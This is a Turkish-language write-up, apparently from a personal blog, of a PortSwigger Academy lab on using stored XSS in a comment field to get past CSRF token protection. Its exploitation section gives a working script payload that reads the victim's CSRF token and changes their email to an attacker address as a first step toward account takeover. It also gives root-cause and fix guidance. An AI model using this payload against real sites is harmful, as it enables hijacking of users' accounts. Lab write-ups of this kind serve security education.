---
title: "Exploiting XSS to bypass CSRF defenses"
short_title: "XSS · CSRF bypass"
slug: xss-bypass-csrf
order: 27
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-perform-csrf"
category: "Cross-Site Scripting"
difficulty: "Practitioner"
tags: [xss, stored-xss, csrf, exploitation, owasp-a03]
description: "Blog yorum alanındaki stored XSS, CSRF token korumasını atlatarak kurbanın e-posta adresini değiştirmek için kullanılıyor."
tldr:
  vuln: "Yorum alanında stored XSS ve CSRF token korumalı e-posta değiştirme işlevi"
  impact: "Kurbanın e-posta adresinin saldırganın kontrolündeki bir adresle değiştirilmesi (hesap devralma ön adımı)"
  root_cause: "Stored XSS, same-origin politikası dahilinde çalıştığı için CSRF token'ını okuyup kullanabiliyor"
  fix: "XSS zafiyetinin giderilmesi; CSRF token'ları tek başına same-origin XSS'e karşı koruma sağlamaz"
---

## Senaryo

Blog uygulamasının yorum fonksiyonu stored XSS'e açık. Kullanıcıların e-posta adresini değiştirme işlevi CSRF token ile korunuyor. Hedef, XSS kullanarak kurbanın e-posta adresini değiştirmek.

## Keşif

E-posta değiştirme formu `/my-account` sayfasında bulunuyor:

```html
<form method="POST" action="/my-account/change-email">
    <input required type="hidden" name="csrf" value="abc123def456">
    <input required type="email" name="email" value="">
    <button type="submit">Update email</button>
</form>
```

İstek:

```http
POST /my-account/change-email HTTP/2
Host: <lab-id>.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

csrf=abc123def456&email=user@example.com
```

CSRF token geçersiz veya eksikse istek reddedilir. Normal bir CSRF saldırısında (farklı bir origin'den) bu token okunamaz, dolayısıyla saldırı başarısız olur.

## Analiz

CSRF token koruması, saldırının **farklı bir origin'den** geldiği senaryolarda etkilidir. Ancak XSS, kurbanın tarayıcısında **aynı origin'de** çalışır. Bu durumda:

1. XSS kodu `/my-account` sayfasını `fetch` ile okuyabilir (same-origin, CORS engeli yok)
2. Yanıttan CSRF token'ını çıkarabilir
3. Token ile birlikte e-posta değiştirme isteği gönderebilir

Same-origin XSS, CSRF korumasını tamamen etkisiz kılar.

## İstismar

Yorum olarak aşağıdaki script gönderilir:

```html
<script>
fetch('/my-account')
    .then(response => response.text())
    .then(html => {
        var token = html.match(/name="csrf" value="([^"]+)"/)[1];
        fetch('/my-account/change-email', {
            method: 'POST',
            headers: {'Content-Type': 'application/x-www-form-urlencoded'},
            body: 'csrf=' + token + '&email=saldirgan@evil.com'
        });
    });
</script>
```

Akış:

1. Kurban blog yazısını ziyaret eder, script çalışır
2. Script, kurbanın oturumu ile `/my-account` sayfasını çeker
3. Yanıttaki HTML'den CSRF token'ı regex ile çıkarılır
4. Token ve yeni e-posta adresi ile `/my-account/change-email` endpoint'ine POST isteği gönderilir
5. Kurbanın e-postası `saldirgan@evil.com` olarak değişir

E-posta değiştirildikten sonra saldırgan parola sıfırlama akışını kullanarak hesabı tamamen devralabilir.

> **NOT** Bu saldırı, `SameSite=Strict` çerez bayrağından etkilenmez çünkü istek aynı site içinden gönderilmektedir. XSS'in gücü, tüm istemci tarafı güvenlik mekanizmalarını atlatabilmesindedir.
{: .note }

## Kök neden

CSRF token'ları yalnızca **çapraz site** saldırılarına karşı koruma sağlar. XSS kodu kurbanın tarayıcısında aynı origin'de çalıştığı için:

- Same-Origin Policy onu engellemez
- CSRF token'ını sayfadan okuyabilir
- Çerezler otomatik olarak eklenir
- Her türlü formu kurban adına gönderebilir

Temel sorun CSRF korumasının yetersizliği değil, stored XSS zafiyetinin varlığıdır.

## Düzeltme

Öncelik sırası:

1. **XSS zafiyetini gidermek** — yorum içeriğine çıktı kodlaması uygulamak
2. **CSP** ile satır içi script'leri engellemek
3. Kritik işlemlerde ek doğrulama (mevcut parolayı sorma, e-posta onayı) istemek

CSRF token'ları, SameSite çerezleri ve diğer CSRF savunmaları XSS varlığında etkisizdir. XSS'in kendisi çözülmelidir.

```php
// E-posta değişikliğinde mevcut parolayı zorunlu kıl
if (!password_verify($currentPassword, $user->passwordHash)) {
    return error('Mevcut parola yanlış');
}
```

## Çıkarımlar

- XSS, CSRF korumasını tamamen atlatır çünkü aynı origin'de çalışır. CSRF token'ları XSS'e karşı savunma değildir.
- Bu lab, XSS'in neden yüksek önem derecesine sahip olduğunu gösterir: saldırgan yalnızca `alert()` çağırmaz, kurbanın hesabında kalıcı değişiklikler yapabilir.
- Derinlemesine savunma önemlidir: XSS giderilse bile kritik işlemlerde ek doğrulama (parola teyidi, e-posta onayı) ikinci bir katman oluşturur.
- E-posta değiştirme, hesap devralma zincirinin ilk adımıdır; ardından parola sıfırlama ile tam kontrol sağlanır.
